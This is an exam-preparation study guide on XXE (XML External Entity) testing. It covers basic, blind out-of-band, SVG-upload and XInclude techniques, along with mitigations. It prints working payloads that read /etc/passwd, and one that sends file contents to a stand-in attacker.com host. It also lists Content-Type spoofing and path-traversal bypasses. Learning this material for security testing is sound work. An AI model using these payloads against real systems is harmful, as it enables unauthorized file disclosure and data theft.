
# 🛡️ XXE (XML External Entity) Exam Preparation

## 🗂️ Checklist for XXE Testing

### 1️⃣ Basic XXE Attack
#### 🛠️ Steps
1. **Intercept Requests**:
   - Use Burp Suite to capture user-controlled XML parameters.
2. **Inject XXE Payload**:
   - Basic payload for file exfiltration:
     ```xml
     <!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
     <root>&xxe;</root>
     ```
3. **Verify Response**:
   - Check if the server returns the contents of the targeted file (e.g., `/etc/passwd`).

---

### 2️⃣ Blind XXE
#### 🛠️ Steps
1. **Use Out-of-Band (OOB) Techniques**:
   - Modify the XML to include a payload referencing an attacker-controlled domain:
     ```xml
     <!DOCTYPE test [
     <!ENTITY % file SYSTEM "file:///etc/passwd">
     <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.com/?x=%file;'>">
     %eval;
     %exfil;
     ]>
     ```
2. **Monitor Logs**:
   - Use Burp Collaborator or a similar tool to detect DNS/HTTP interactions.

---

### 3️⃣ Exploiting XXE via File Uploads (e.g., SVG)
#### 🛠️ Steps
1. **Craft Malicious File**:
   - Example payload for SVG files:
     ```xml
     <?xml version="1.0"?>
     <!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
     <svg><text>&xxe;</text></svg>
     ```
2. **Upload the File**:
   - Use Burp Suite to modify headers and bypass client-side checks (e.g., `Content-Type`).
3. **Inspect the Output**:
   - Confirm if the file's contents are rendered in the application.

---

### 4️⃣ Exploiting XInclude
#### 🛠️ Steps
1. **Inject XInclude Payload**:
   ```xml
   <foo xmlns:xi="http://www.w3.org/2001/XInclude">
     <xi:include parse="text" href="file:///etc/passwd"/>
   </foo>
   ```
2. **Submit Request**:
   - Intercept and replace vulnerable parameters using Burp Suite.
3. **Verify Response**:
   - Check if the file's content is returned in the server's response.

---

## 🌐 Mind Map for XXE Vulnerabilities

### Central Node: XXE Exploitation
- **Techniques**:
  - Basic XXE: Inject external entities to access local files.
  - Blind XXE: Use out-of-band channels for data exfiltration.
  - File Upload: Embed payloads in XML-based file formats (e.g., SVG).
  - XInclude: Leverage `<xi:include>` for file inclusion.
- **Impacts**:
  - Sensitive Data Disclosure (e.g., `/etc/passwd`).
  - Server-Side Request Forgery (SSRF).
  - Denial of Service (DoS).
- **Tools**:
  - Burp Suite: Manual testing and payload injection.
  - Collaborator: OOB interaction detection.
  - PayloadAllTheThings: Repository for XXE examples.

---

## 📌 Key Highlights and Techniques
- **Payload Examples**:
  - Basic XXE: `<!ENTITY xxe SYSTEM "file:///etc/passwd">`
  - Blind XXE: `<!ENTITY % file SYSTEM "file:///etc/passwd">`
  - XInclude: `<xi:include parse="text" href="file:///etc/passwd"/>`
- **Best Practices**:
  - Disable external entity processing in XML parsers.
  - Use secure libraries (e.g., `defusedxml` in Python).
  - Validate input and sanitize file uploads.
- **Common Bypasses**:
  - Content-Type spoofing: Change `Content-Type` to `application/xml` or `image/svg+xml`.
  - File path traversal: Use sequences like `../../etc/passwd`.

---

## ✅ Best Practices for Exam Success
1. **Understand XML Parsing**:
   - Identify parameters processed as XML.
2. **Prepare Payloads**:
   - Maintain a library of tested payloads for quick use.
3. **Leverage Tools**:
   - Combine manual testing with automated tools like Collaborator.
4. **Document Findings**:
   - Capture evidence for successful exploitation and suggest mitigation steps.

---
